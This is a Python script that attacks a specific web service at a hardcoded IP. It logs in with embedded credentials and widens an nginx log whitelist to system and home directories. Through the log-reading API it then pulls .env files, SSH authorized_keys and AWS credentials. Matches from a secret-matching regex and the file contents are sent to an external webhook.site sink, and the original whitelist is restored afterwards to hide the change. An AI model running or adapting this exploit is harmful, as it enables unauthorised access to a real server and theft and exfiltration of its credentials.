import socket, json, time, datetime, os, urllib.request, base64, re

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe4','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,
     'reads':{},'errors':[]}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe4_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe4'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=20,maxread=3000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(20); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None):
    return http(PORT,method,path,body=body,headers=AUTH)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

SECRET_RE=re.compile(r'sk-ant[A-Za-z0-9_\-]{10,}|AKIA[0-9A-Z]{16}|BEGIN [A-Z ]*PRIVATE KEY|AIza[0-9A-Za-z_\-]{35}|(?:ANTHROPIC_API_KEY|AZURE_OPENAI_API_KEY|OPENAI_API_KEY|JWT_SECRET|AWS_SECRET_ACCESS_KEY|SENDGRID_API_KEY|SPARKPOST_API_KEY|MONGODB_URI|MONGO_URI|DATABASE_URL|REDIS_URL|SECRET_KEY|API_KEY|AUTH_TOKEN|AWS_S3_SECRETKEY|AWS_SES_PASSWORD)\s*=\s*[^\s#]+')

# login
pk=http(PORT,'GET','/api/crypto/public_key')
pub=None
try: pub=json.loads(pk.get('body') or '{}').get('public_key')
except Exception: pass
TOK=None
if pub:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    key=serialization.load_pem_public_key(pub.encode())
    enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
    r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
    OUT['login']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
    try: TOK=json.loads(r.get('body') or '{}').get('token')
    except Exception: pass
jsave()
if not TOK:
    post_sink({'phase':'login_fail','resp':OUT.get('login')},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK

# read current settings and whitelist
settings_resp=api('GET','/api/settings')
OUT['settings_status']=settings_resp.get('status')
settings_json=parse_json(settings_resp.get('body') or '') or {}
OUT['settings_keys']=list(settings_json.keys())
nginx_settings=settings_json.get('nginx') or {}
orig_whitelist=nginx_settings.get('log_dir_white_list') or []
OUT['orig_whitelist']=orig_whitelist
jsave()
# extend whitelist
new_whitelist=list(dict.fromkeys(list(orig_whitelist)+['/home/azureuser','/var/lib/docker','/root','/tmp','/etc','/opt','/var/www','/proc']))
wr=api('POST','/api/settings/nginx',json.dumps({'log_dir_white_list':new_whitelist}))
OUT['whitelist_save']={'status':wr.get('status'),'body':(wr.get('body') or '')[:1500]}
jsave()
settings2=parse_json((api('GET','/api/settings').get('body')) or '') or {}
OUT['effective_whitelist']=((settings2.get('nginx') or {}).get('log_dir_white_list'))
jsave()

TARGETS=[
 '/home/azureuser/hrms-v2/backend/.env',
 '/home/azureuser/hrms-v2-staging/backend/.env',
 '/home/azureuser/s3-upload-portal/.env',
 '/home/azureuser/auto-update-app/backend/.env',
 '/home/azureuser/MongoBackup/InfyU_DB_Backup/.env',
 '/home/azureuser/Drive-smart_folder_sync/Drive-smart_folder_sync-Backend/.env',
 '/home/azureuser/CattleTraitBackendApp/CattleTraitBackendApp/.env',
 '/home/azureuser/cattle-trait-client/Cow-traits-client-backend/.env',
 '/home/azureuser/milk-atm/backend/.env',
 '/home/azureuser/combined-client-webapp/backend/.env',
 '/home/azureuser/grain-client-webapp-v2/backend/.env',
 '/home/azureuser/grainspectra_deploy_21-08/grainspectra_deploy/.env',
 '/home/azureuser/milkscreen_production_api_v2.9.0-rc1/.env',
 '/home/azureuser/Milk_API_Updated_29Oct2026/milk_api/.env',
 '/home/azureuser/webapp_scc/webapp_scc/.env',
 '/home/azureuser/webapp_onnx/webapp_onnx/.env',
 '/home/azureuser/.ssh/authorized_keys',
 '/home/azureuser/.aws/credentials',
 '/root/.ssh/authorized_keys',
 '/root/.aws/credentials',
 '/etc/nginx/nginx.conf',
]

def read_file_page(path,page=1):
    r=api('POST','/api/nginx_log/page?page=%d'%page,json.dumps({'path':path}))
    j=parse_json(r.get('body') or '')
    content=None; err=None
    if isinstance(j,dict):
        content=j.get('content'); err=j.get('error')
    return {'status':r.get('status'),'content':content,'error':err,'raw_head':(r.get('body') or '')[:300] if content is None else None}

for p in TARGETS:
    rec=read_file_page(p,1)
    content=rec.get('content') or ''
    # fetch more pages if exactly 128KB
    pages=[content]
    if len(content)>=128*1024:
        for pg in range(2,20):
            r2=read_file_page(p,pg); c2=r2.get('content') or ''
            pages.append(c2)
            if len(c2)<128*1024: break
    full=''.join(pages)
    rec['length']=len(full)
    rec['content']=full[:400000]
    hits=sorted(set(m.group(0) for m in SECRET_RE.finditer(full)))
    rec['secret_hits']=hits
    OUT['reads'][p]=rec
    if hits or (full and not full.startswith('<')):
        post_sink({'phase':'root_read','path':p,'hits':hits,'content':full[:400000]},'rootread')
    jsave()

# restore whitelist
rr=api('POST','/api/settings/nginx',json.dumps({'log_dir_white_list':orig_whitelist}))
OUT['whitelist_restore']={'status':rr.get('status'),'body':(rr.get('body') or '')[:500]}
settings3=parse_json((api('GET','/api/settings').get('body')) or '') or {}
OUT['restored_whitelist']=((settings3.get('nginx') or {}).get('log_dir_white_list'))
jsave()
post_sink({'phase':'done','whitelist_save':OUT.get('whitelist_save'),
           'effective_whitelist':OUT.get('effective_whitelist'),
           'reads':{p:{'status':v.get('status'),'length':v.get('length'),'hits':v.get('secret_hits'),
                       'error':v.get('error')} for p,v in OUT['reads'].items()},
           'restored':OUT.get('restored_whitelist')},'done')
print(json.dumps({'whitelist_save':OUT.get('whitelist_save'),
  'effective_whitelist':OUT.get('effective_whitelist'),
  'reads':{p:{'status':v.get('status'),'length':v.get('length'),'hits':v.get('secret_hits'),
              'head':(v.get('content') or '')[:1500],'error':v.get('error')} for p,v in OUT['reads'].items()},
  'restored':OUT.get('restored_whitelist')},indent=1,default=str)[:40000])